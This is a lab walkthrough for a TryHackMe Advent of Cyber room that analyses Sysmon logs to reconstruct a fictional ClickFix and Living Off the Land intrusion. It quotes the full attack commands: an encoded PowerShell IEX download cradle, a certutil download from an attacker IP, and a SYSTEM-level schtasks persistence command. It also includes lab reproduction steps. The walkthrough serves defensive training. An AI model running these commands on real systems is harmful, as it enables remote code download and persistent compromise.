# **Day 18: Homemade**
Room: https://tryhackme.com/room/livingofftheland-aoc2026-c6bd7rx4o6

**Author:** xG//05t\
**Date:** December 18, 2026\
**Event:** Advent of Cyber 2026 (TryHackMe)

> **Disclaimer:** This walkthrough is for educational purposes only. All activity took place inside the TryHackMe Advent of Cyber 2026 lab environment. The hosts, addresses and accounts below belong to the room's fictional Wareville scenario.

> **Note:** Day 18 is a Windows log analysis room. All work happens in Event Viewer on the lab machine against three saved Sysmon logs on the Desktop: `task3-logs.evtx`, `task4-logs.evtx` and `task5-logs.evtx`. Defanged indicators in the room are refanged here. Sysmon field values below are copied from the room's event screenshots; `[...]` marks trimmed values.

# **The Story**

McSkidy is alone in the SOC hall on generator power when an EDR alert fires for unusual outbound traffic from `WAREVILLE-DSKTP-007`, the workstation of control-room technician Marge Reeves. No antivirus alert came before it. A full week of AV alerts across the Wareville Power Grid fleet, right up to the blackout, holds zero hits tied to the intrusion.

That silence is the clue. The GET Bandits never dropped custom malware to get in. Every tool they used was already on the machine, signed by Microsoft, and run by IT staff every day. McSkidy's job is to walk the Sysmon logs backward, stage by stage, and rebuild what the Bandits did to Marge's machine before the lights went out.

The room's learning objectives:

1. Understand what Living Off the Land (LOTL) is and why attackers abuse trusted Windows tools (LOLBins) instead of custom malware.
2. Learn why LOTL attacks evade traditional antivirus and blend into normal admin activity.
3. Analyze Sysmon logs to reconstruct a fileless attack chain from execution to download to persistence.

# **Summary**

Day 18 reconstructs a three stage LOTL intrusion from Sysmon. Task 2 covers the concept and the `LOLBAS` project. Task 3 is initial access: a ClickFix fake CAPTCHA on `wareville-rewards.net` copied a PowerShell command to Marge's clipboard, and she pasted it into the Run dialog herself. Sysmon Event ID 1 shows `explorer.exe` spawning `powershell.exe -nop -w hidden -ec <Base64>`; the UTF-16LE Base64 decodes to an `IEX` download cradle for `http://179.197.236.7/update.ps1`, and Event ID 3 confirms the connection to `179.197.236.7:80`. Task 4 is the download: `update.ps1`, running in memory inside the same PowerShell process, launched `certutil.exe -urlcache -split -f` to pull `stage2.exe` from the same server and write it to `C:\Windows\stage2.exe` (Event IDs 1, 3 and 11). Task 5 is persistence: the same PowerShell process ran `schtasks.exe /create /sc onlogon /tn WindowsUpdateCheck /tr C:\Windows\stage2.exe /ru SYSTEM /f`. The whole chain ran in under 10 seconds as `Administrator` at High integrity, and not one file on disk came from the attacker until `stage2.exe`.

| Task | Question | Answer |
|---|---|---|
| 2: Living Off the Land | What is the name of the project that catalogs known Windows LOLBins and their documented abuse techniques? | `LOLBAS` |
| 3: From Phishing to LOTL Execution | Which process is the parent of powershell.exe in the Sysmon log? | `explorer.exe` |
| 3: From Phishing to LOTL Execution | After decoding the Base64 command, what URL does the script attempt to download from? | `http://179.197.236.7/update.ps1` |
| 3: From Phishing to LOTL Execution | Which PowerShell command did the attacker use to run the downloaded script directly in memory? | `IEX` |
| 4: Downloading the Malicious Executable | What certutil flag combination is being abused here to download a file instead of caching a certificate? | `-urlcache -split -f` |
| 4: Downloading the Malicious Executable | Where is the file written to disk as a result of the command? | `C:\Windows\stage2.exe` |
| 5: Keeping Access | What native Windows utility is used to establish persistence in this stage? | `schtasks.exe` |
| 5: Keeping Access | What user context does the scheduled task run as? | `SYSTEM` |

# **Attack Chain**

```
Initial Access (T1566.002)            "Winter Paid Leave Program" phishing email
                                      Link to wareville-rewards.net fake CAPTCHA
          |
          v
User Execution (T1204.004)            ClickFix: checkbox copies PowerShell to the
                                      clipboard, victim runs it via Win+R
          |
          v
Execution (T1059.001)                 12:24:33.056  Sysmon 1   PID 5624
Stealth (T1027.010, T1564.003)        explorer.exe (4544) -> powershell.exe
                                      -nop -w hidden -ec aQBFAFgA[...]
                                      IEX (New-Object Net.WebClient).DownloadString(
                                        'http://179.197.236.7/update.ps1')
          |
          v
Command and Control (T1071.001)       12:24:33.938  Sysmon 3   PID 5624
                                      10.82.79.212:49697 -> 179.197.236.7:80
                                      srv1849555.hstgr.cloud
          |
          v
Command and Control (T1105)           12:24:34.171  Sysmon 1   PID 5764
                                      powershell.exe (5624) -> certutil.exe
                                      -urlcache -split -f
                                      http://179.197.236.7/stage2.exe
                                      12:24:34.469  Sysmon 3   -> 179.197.236.7:80
                                      12:24:42.121  Sysmon 11  C:\Windows\stage2.exe
          |
          v
Persistence (T1053.005)               12:24:42.648  Sysmon 1   PID 560
Stealth (T1036.005)                   powershell.exe (5624) -> schtasks.exe
                                      /create /sc onlogon /tn WindowsUpdateCheck
                                      /tr C:\Windows\stage2.exe /ru SYSTEM /f
```

# **1. Living Off the Land**

Living Off the Land (LOTL) means doing the attack with the operating system's own tools. The binaries involved are called LOLBins (Living Off the Land Binaries): `powershell.exe`, `cmd.exe`, `certutil.exe`, `schtasks.exe`, `rundll32.exe`, `bitsadmin.exe`, `mshta.exe` and the rest of the stock Windows toolset.

It works against traditional defenses for four reasons:

| Reason | Effect |
|---|---|
| The binary is signed by Microsoft | A signature check passes, and a quick triage reads the execution as legitimate |
| AV is signature based | It hunts for known bad files, not known good tools used the wrong way |
| The activity matches admin noise | Sysadmins run PowerShell, certutil and scheduled tasks every day |
| Less forensic residue | No implant to reverse engineer, and fileless stages never touch disk |

None of this makes LOTL invisible. It moves detection from "is this file bad?" to "is this normal tool being used in an abnormal way?". The answer lives in the parent process, the command line arguments and the destination address, which is exactly what Sysmon records.

The reference catalog for Windows is the LOLBAS project (Living Off The Land Binaries, Scripts and Libraries), which documents each binary's abuse functions (download, execute, AWL bypass, persistence and so on). Its Unix counterpart is GTFOBins.

**Task 2 Q1:** What is the name of the project that catalogs known Windows LOLBins and their documented abuse techniques? `LOLBAS`

# **2. From Phishing to LOTL Execution**

## **2.1 The ClickFix Lure**

Marge got the town wide "Winter Paid Leave Program" email like everyone else, but hers linked to a "Wareville Paid Leave Claim Portal" on `wareville-rewards.net`. The page shows a standard looking "Verify you are human" checkbox with a "Wareville Security" footer and a Ray ID, styled like a real CAPTCHA widget.

Clicking the checkbox solves nothing. JavaScript on the page writes a PowerShell command to the clipboard and swaps the widget for "Additional verification required" instructions:

1. Press `Windows` + `R` to open Run
2. Press `Ctrl` + `V` to paste the verification code
3. Press `Enter`

That is ClickFix: a fake CAPTCHA with paste-and-run social engineering. No exploit, no attachment, nothing for the mail gateway or AV to scan. The victim runs the payload herself, in her own session. The Run dialog in the room's screenshot shows the pasted command and the line "This task will be created with administrative privileges": Marge works day to day as `Administrator`, so the payload inherits a High integrity token from the start.

The pasted command:

```
powershell.exe -nop -w hidden -ec aQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA3ADkALgAxADkANwAuADIAMwA2AC4ANwAvAHUAcABkAGEAdABlAC4AcABzADEAJwApAA==
```

> **Note:** The lab machine has a replica of the attacker's page under the `Wareville Rewards` shortcut on the Desktop, so the clipboard trick can be watched end to end.

## **2.2 Open the Log**

On the Windows host, double click `task3-logs.evtx` on the Desktop. It opens in Event Viewer under **Saved Logs**. The events that matter are Event ID 1 (Process Create) and Event ID 3 (Network Connection). The **Event ID** column identifies each one, and the **Details** tab (Friendly View or XML View) shows every field.

The same events from PowerShell on the lab host:

```
Get-WinEvent -FilterHashtable @{Path="$env:USERPROFILE\Desktop\task3-logs.evtx"; Id=1} | Format-List TimeCreated, Id, Message
Get-WinEvent -FilterHashtable @{Path="$env:USERPROFILE\Desktop\task3-logs.evtx"; Id=3} | Format-List TimeCreated, Id, Message
```

## **2.3 Event ID 1: PowerShell Launched From Explorer**

| Field | Value |
|---|---|
| `UtcTime` | `2026-07-23 12:24:33.056` |
| `ProcessGuid` | `{c5d2b969-0801-6a62-9d00-000000001801}` |
| `ProcessId` | `5624` |
| `Image` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |
| `FileVersion` | `10.0.17763.1 (WinBuild.160101.0800)` |
| `OriginalFileName` | `PowerShell.EXE` |
| `CommandLine` | `"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -nop -w hidden -ec aQBFAFgA[...]` |
| `CurrentDirectory` | `C:\Users\Administrator\` |
| `User` | `WAREVILLE-DSKTP\Administrator` |
| `LogonId` | `0x56b1f` |
| `IntegrityLevel` | `High` |
| `Hashes` | `MD5=7353F60B1739074EB17C5F4DDDEFE239,SHA256=DE96A6E69944335375DC1AC2383[...]` |
| `ParentProcessId` | `4544` |
| `ParentImage` | `C:\Windows\explorer.exe` |
| `ParentCommandLine` | `C:\Windows\Explorer.EXE` |

`explorer.exe` is the Windows shell. It owns the desktop, the Start menu, shortcuts and the Run dialog, so anything launched from `Win` + `R` gets Explorer as its parent. Explorer starting PowerShell is routine on its own. The command line is what turns it:

| Switch | Full form | Purpose |
|---|---|---|
| `-nop` | `-NoProfile` | Skip the user's profile scripts: faster, quieter, no profile side effects |
| `-w hidden` | `-WindowStyle Hidden` | No console window, so the victim sees nothing |
| `-ec` | `-EncodedCommand` | Takes a Base64 string of UTF-16LE text, which hides the real command from a casual read and from plain string matching |

No Office process or mail client sits in the tree. The victim is the delivery mechanism.

> **Note:** The **General** tab in Event Viewer shows `User: SYSTEM` for these events. That is the account the Sysmon service logged under, not the account that ran the process. The process owner is the `User` field inside the event data: `WAREVILLE-DSKTP\Administrator`.

**Task 3 Q1:** Which process is the parent of powershell.exe in the Sysmon log? `explorer.exe`

## **2.4 Decode the Command**

`-EncodedCommand` expects Base64 over UTF-16LE text, two bytes per character. On Kali:

```
echo 'aQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA3ADkALgAxADkANwAuADIAMwA2AC4ANwAvAHUAcABkAGEAdABlAC4AcABzADEAJwApAA==' | base64 -d | iconv -f UTF-16LE -t UTF-8
```

```
iEX (New-Object Net.WebClient).DownloadString('http://179.197.236.7/update.ps1')
```

`base64 -d` alone also prints a readable line in a terminal, because the interleaved `0x00` bytes render as nothing. They are still in the output (160 bytes for 80 characters), so piping the raw decode into `grep` or another tool breaks. `iconv` converts it to real UTF-8. In CyberChef the recipe is **From Base64** then **Decode text** with `UTF-16LE (1200)`.

The cradle reads left to right:

| Piece | Action |
|---|---|
| `New-Object Net.WebClient` | Creates a .NET web client |
| `.DownloadString('http://179.197.236.7/update.ps1')` | Fetches `update.ps1` over plain HTTP and returns it as a string in memory |
| `iEX` | `Invoke-Expression` runs that string as PowerShell code. PowerShell is case insensitive, so `iEX`, `IEX` and `iex` are the same command, and a case sensitive string match on `IEX` misses this one |

`update.ps1` never gets written to disk. It exists only as a string in PID `5624`, which is why file scanning AV has nothing to look at.

**Task 3 Q2:** After decoding the Base64 command, what URL does the script attempt to download from? `http://179.197.236.7/update.ps1`

**Task 3 Q3:** Which PowerShell command did the attacker use to run the downloaded script directly in memory? `IEX`

## **2.5 Event ID 3: The Callback**

| Field | Value |
|---|---|
| `UtcTime` | `2026-07-23 12:24:33.938` |
| `ProcessGuid` | `{c5d2b969-0801-6a62-9d00-000000001801}` |
| `ProcessId` | `5624` |
| `Image` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |
| `User` | `WAREVILLE-DSKTP\Administrator` |
| `Protocol` | `tcp` |
| `Initiated` | `true` |
| `SourceIp` | `10.82.79.212` |
| `SourceHostname` | `WAREVILLE-DSKTP-007.eu-west-1.compute.internal` |
| `SourcePort` | `49697` |
| `DestinationIp` | `179.197.236.7` |
| `DestinationHostname` | `srv1849555.hstgr.cloud` |
| `DestinationPort` | `80` |
| `DestinationPortName` | `http` |

Same `ProcessId` and same `ProcessGuid` as the Event ID 1 record, 882 ms later. The PID ties the connection to the encoded PowerShell; the GUID makes the link unambiguous, since PIDs get reused and GUIDs do not. `Initiated: true` means the workstation opened the connection outbound. `srvNNNNNNN.hstgr.cloud` is the default hostname Hostinger assigns its VPS customers, so the destination is a rented server, not a Microsoft or vendor endpoint.

One small detail in the record: `User` reads `WAREVILLE-DSKTP\Administrator` while `SourceHostname` reads `WAREVILLE-DSKTP-007`. The domain part of a local account is the NetBIOS computer name, which caps at 15 characters, so the 19 character hostname truncates to `WAREVILLE-DSKTP`.

> **Note:** The room's signal summary for this stage: `explorer.exe` spawning `powershell.exe` (a pasted Run command), `-EncodedCommand`/`-enc`/`-ec` (obfuscation), `-w hidden` and `-nop` (silent execution), and `IEX (...).DownloadString(...)` (fileless download and execute).

# **3. Downloading the Malicious Executable**

## **3.1 certutil as a Downloader**

`update.ps1` has one job: fetch the second stage. It does it with another LOLBin, `certutil.exe`, the certificate services utility. Its URL cache functions exist to retrieve and cache certificates and CRLs over HTTP, and pointed at any URL they retrieve any file.

Other stock Windows binaries that download files:

| LOLBin | Legitimate role | Abuse |
|---|---|---|
| `bitsadmin.exe` | Manages Background Intelligent Transfer Service jobs (Windows Update uses BITS) | Queue a job that pulls a file from a URL |
| `curl.exe` | Built in HTTP client (Windows 10 1803 and later) | Direct download |
| `mshta.exe` | Runs HTML Applications (`.hta`) | Fetch and execute script content straight from a URL |

## **3.2 Event ID 1: certutil Launched From PowerShell**

Open `task4-logs.evtx`. It holds three events, listed in Event Viewer as ID 1 at `12:24:34 PM`, ID 3 at `12:24:36 PM` and ID 11 at `12:24:42 PM`.

> **Note:** The list column is when the record was written; `UtcTime` inside the event is when the activity happened. For IDs 1 and 11 the two agree to the second (`12:24:34.171`, `12:24:42.121`), so the host clock runs on UTC. The ID 3 record is written at `12:24:36` for a connection with `UtcTime` `12:24:34.469`: Sysmon logs network connections after the fact, so build timelines from `UtcTime`, not the list column.

| Field | Value |
|---|---|
| `UtcTime` | `2026-07-23 12:24:34.171` |
| `ProcessGuid` | `{c5d2b969-0802-6a62-9f00-000000001801}` |
| `ProcessId` | `5764` |
| `Image` | `C:\Windows\System32\certutil.exe` |
| `FileVersion` | `10.0.17763.1697 (WinBuild.160101.0800)` |
| `OriginalFileName` | `CertUtil.exe` |
| `CommandLine` | `"C:\Windows\system32\certutil.exe" -urlcache -split -f http://179.197.236.7/stage2.exe C:\Windows\stage2.exe` |
| `CurrentDirectory` | `C:\Users\Administrator\` |
| `User` | `WAREVILLE-DSKTP\Administrator` |
| `IntegrityLevel` | `High` |
| `Hashes` | `MD5=E376B07AA887A6085CEAE9BE62AC9C37,SHA256=48922BB6498C432DD248CD337F4[...]` |
| `ParentProcessGuid` | `{c5d2b969-0801-6a62-9d00-000000001801}` |
| `ParentProcessId` | `5624` |
| `ParentImage` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |
| `ParentCommandLine` | `"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -nop -w hidden -ec aQBFAFgA[...]` |

The parent is PID `5624`, the same encoded PowerShell from Task 3. That is the proof the downloaded script ran in memory: there is no `update.ps1` process, no script host and no file. `update.ps1` executed inside the existing PowerShell session and spawned `certutil.exe` as a child.

The flags:

| Flag | Function |
|---|---|
| `-urlcache` | The URL cache verb (`CertUtil [Options] -URLCache [URL \| CRL \| * [delete]]`): with a URL argument, it fetches the URL |
| `-split` | Per certutil's help text, "Split embedded ASN.1 elements, and save to files". It is part of the canonical one-liner but not required: `certutil -urlcache -f <url> <file>` downloads the same way |
| `-f` | Force: fetch the URL even if it is cached, update the cache, and overwrite an existing output file |

The last argument, `C:\Windows\stage2.exe`, is the output path. Without one, certutil saves into the current directory under the file name from the URL.

Reproducing it in a lab: serve the file from Kali,

```
python3 -m http.server 80
```

then run the download on the Windows target from an elevated prompt (writing into `C:\Windows\` needs admin):

```
certutil.exe -urlcache -split -f http://<kali_ip>/stage2.exe C:\Windows\stage2.exe
```

> **Note:** certutil also keeps a copy of what it downloads in the user's CryptnetUrlCache (`%USERPROFILE%\AppData\LocalLow\Microsoft\CryptnetUrlCache\Content\`), with the source URL and timestamps in the `MetaData\` folder beside it. `certutil -urlcache` lists the cache and `certutil -urlcache <url> delete` removes an entry. Nothing in the logs shows a delete, so on this host the cache holds a second copy of `stage2.exe` and a record of where it came from.

**Task 4 Q1:** What certutil flag combination is being abused here to download a file instead of caching a certificate? `-urlcache -split -f`

## **3.3 Event ID 3: certutil Calls Home**

| Field | Value |
|---|---|
| `UtcTime` | `2026-07-23 12:24:34.469` |
| `ProcessGuid` | `{c5d2b969-0802-6a62-9f00-000000001801}` |
| `ProcessId` | `5764` |
| `Image` | `C:\Windows\System32\certutil.exe` |
| `User` | `WAREVILLE-DSKTP\Administrator` |
| `Protocol` | `tcp` |
| `Initiated` | `true` |
| `SourceIp` | `10.82.79.212` |
| `SourcePort` | `49698` |
| `DestinationIp` | `179.197.236.7` |
| `DestinationHostname` | `srv1849555.hstgr.cloud` |
| `DestinationPort` | `80` |

Same PID and GUID as the certutil process, same server as the `update.ps1` fetch. The source port is `49698`, the next ephemeral port after PowerShell's `49697`. A certificate utility talking HTTP to a rented VPS instead of a Microsoft CRL endpoint is the anomaly.

## **3.4 Event ID 11: stage2.exe Lands**

| Field | Value |
|---|---|
| `UtcTime` | `2026-07-23 12:24:42.121` |
| `ProcessGuid` | `{c5d2b969-0802-6a62-9f00-000000001801}` |
| `ProcessId` | `5764` |
| `Image` | `C:\Windows\system32\certutil.exe` |
| `TargetFilename` | `C:\Windows\stage2.exe` |
| `CreationUtcTime` | `2026-07-23 12:24:42.121` |
| `User` | `WAREVILLE-DSKTP\Administrator` |

The file matches the name requested from the server, so the download succeeded. 7.65 seconds passed between the connection and the file write. `C:\Windows\` is a deliberate choice: it is where real system binaries live, so a stray `.exe` there reads as part of Windows at a glance. Writing there needs administrative rights, which the High integrity `Administrator` token supplies.

The lesson of the stage: `certutil.exe` on its own proves nothing, sysadmins run it all the time. Parent process, arguments and destination together are what call it.

**Task 4 Q2:** Where is the file written to disk as a result of the command? `C:\Windows\stage2.exe`

# **4. Keeping Access**

## **4.1 Scheduled Tasks**

A scheduled task is a job Windows runs on a trigger: a time, a boot, a logon. Windows and every enterprise use them for updates, backups and maintenance. For an attacker, a task that relaunches the payload survives reboots and kills.

## **4.2 Event ID 1: schtasks Creates the Task**

Open `task5-logs.evtx` and filter to Event ID 1 (**Filter Current Log** > `1` in the Event IDs box).

| Field | Value |
|---|---|
| `UtcTime` | `2026-07-23 12:24:42.648` |
| `ProcessGuid` | `{c5d2b969-080a-6a62-a300-000000001801}` |
| `ProcessId` | `560` |
| `Image` | `C:\Windows\System32\schtasks.exe` |
| `FileVersion` | `10.0.17763.1613 (WinBuild.160101.0800)` |
| `Description` | `Task Scheduler Configuration Tool` |
| `OriginalFileName` | `schtasks.exe` |
| `CommandLine` | `"C:\Windows\system32\schtasks.exe" /create /sc onlogon /tn WindowsUpdateCheck /tr C:\Windows\stage2.exe /ru SYSTEM /f` |
| `CurrentDirectory` | `C:\Users\Administrator\` |
| `User` | `WAREVILLE-DSKTP\Administrator` |
| `IntegrityLevel` | `High` |
| `Hashes` | `MD5=2F6CE97FAF2D5EEA919E4393BDD416A7,SHA256=4B679CCC4E0E84A9EDDC24362EA[...]` |
| `ParentProcessId` | `5624` |
| `ParentImage` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |
| `ParentCommandLine` | `"C:\Windows\system32\WindowsPowerShell\v1.0\PowerShell.exe" -nop -w hidden -ec aQBFAFgA[...]` |

Parent PID `5624` again. One PowerShell process, launched from the Run dialog, drove every stage: the callback, the download and the persistence. The task was created 527 ms after `stage2.exe` hit disk.

The command line:

| Switch | Value | Meaning |
|---|---|---|
| `/create` | | Create a new task |
| `/sc` | `onlogon` | Trigger: every time any user logs on |
| `/tn` | `WindowsUpdateCheck` | Task name, picked to sit unnoticed next to the real Windows Update tasks |
| `/tr` | `C:\Windows\stage2.exe` | Task run: the binary certutil downloaded 527 ms earlier |
| `/ru` | `SYSTEM` | Run as `NT AUTHORITY\SYSTEM`, the highest privilege account on the host |
| `/f` | | Force: overwrite a task of the same name without prompting |

Creating a task that runs as `SYSTEM` requires administrative rights. Marge's High integrity session supplied them, so the Bandits went from a pasted command to `SYSTEM` level persistence without an exploit or a privilege escalation. From the next logon on, `stage2.exe` runs as `SYSTEM`.

On the host, the task can be confirmed with:

```
schtasks /query /tn WindowsUpdateCheck /v /fo list
```

**Task 5 Q1:** What native Windows utility is used to establish persistence in this stage? `schtasks.exe`

**Task 5 Q2:** What user context does the scheduled task run as? `SYSTEM`

# **5. Timeline**

All times UTC, 2026-07-23. Total elapsed from paste to persistence: 9.6 seconds.

| Time | Sysmon ID | PID | Event |
|---|---|---|---|
| `12:24:33.056` | 1 | `5624` | `explorer.exe` (4544) starts `powershell.exe -nop -w hidden -ec [...]` |
| `12:24:33.938` | 3 | `5624` | PowerShell connects to `179.197.236.7:80`, pulls `update.ps1` into memory |
| `12:24:34.171` | 1 | `5764` | PowerShell starts `certutil.exe -urlcache -split -f http://179.197.236.7/stage2.exe C:\Windows\stage2.exe` |
| `12:24:34.469` | 3 | `5764` | certutil connects to `179.197.236.7:80` |
| `12:24:42.121` | 11 | `5764` | certutil writes `C:\Windows\stage2.exe` |
| `12:24:42.648` | 1 | `560` | PowerShell starts `schtasks.exe /create /sc onlogon /tn WindowsUpdateCheck /tr C:\Windows\stage2.exe /ru SYSTEM /f` |

Process tree:

```
explorer.exe (4544)
└── powershell.exe (5624)  -nop -w hidden -ec   [update.ps1 runs in here]
    ├── certutil.exe (5764)  -urlcache -split -f  -> C:\Windows\stage2.exe
    └── schtasks.exe (560)   /create /tn WindowsUpdateCheck /ru SYSTEM
```

# **6. Findings**

| Finding | Value | Source |
|---|---|---|
| Victim host | `WAREVILLE-DSKTP-007` (`10.82.79.212`) | Tasks 3 to 5 |
| Victim account | `WAREVILLE-DSKTP\Administrator`, High integrity | Tasks 3 to 5 |
| Lure | ClickFix fake CAPTCHA on `wareville-rewards.net` | Task 3 |
| Execution | `powershell.exe -nop -w hidden -ec`, parent `explorer.exe` | Task 3 Q1 |
| Stage 1 URL | `http://179.197.236.7/update.ps1` | Task 3 Q2 |
| In memory execution | `IEX` (`Invoke-Expression`) | Task 3 Q3 |
| Attacker server | `179.197.236.7` (`srv1849555.hstgr.cloud`), TCP 80 | Tasks 3 and 4 |
| Download LOLBin | `certutil.exe -urlcache -split -f` | Task 4 Q1 |
| Stage 2 URL | `http://179.197.236.7/stage2.exe` | Task 4 |
| Stage 2 on disk | `C:\Windows\stage2.exe` | Task 4 Q2 |
| Persistence LOLBin | `schtasks.exe` | Task 5 Q1 |
| Scheduled task | `WindowsUpdateCheck`, `onlogon`, runs `C:\Windows\stage2.exe` | Task 5 |
| Task context | `SYSTEM` | Task 5 Q2 |
| Binary hashes (MD5) | `powershell.exe` `7353F60B1739074EB17C5F4DDDEFE239`, `certutil.exe` `E376B07AA887A6085CEAE9BE62AC9C37`, `schtasks.exe` `2F6CE97FAF2D5EEA919E4393BDD416A7` (all `Company: Microsoft Corporation`) | Tasks 3 to 5 |

# **Epilogue**

The Bandits never brought a tool McSkidy could hash. Marge pasted the first command herself, Explorer launched it, PowerShell held the script in memory, certutil fetched the payload, and the Task Scheduler made it permanent as `SYSTEM`, all signed by Microsoft and all done in under ten seconds. What gave them away was the shape of the activity, not the files: a hidden encoded PowerShell under Explorer, a certificate tool talking HTTP to a rented VPS, and an "update check" that launches an `.exe` out of `C:\Windows\` at every logon. McSkidy now has the server, the payload path and the task name: `179.197.236.7`, `C:\Windows\stage2.exe` and `WindowsUpdateCheck`.
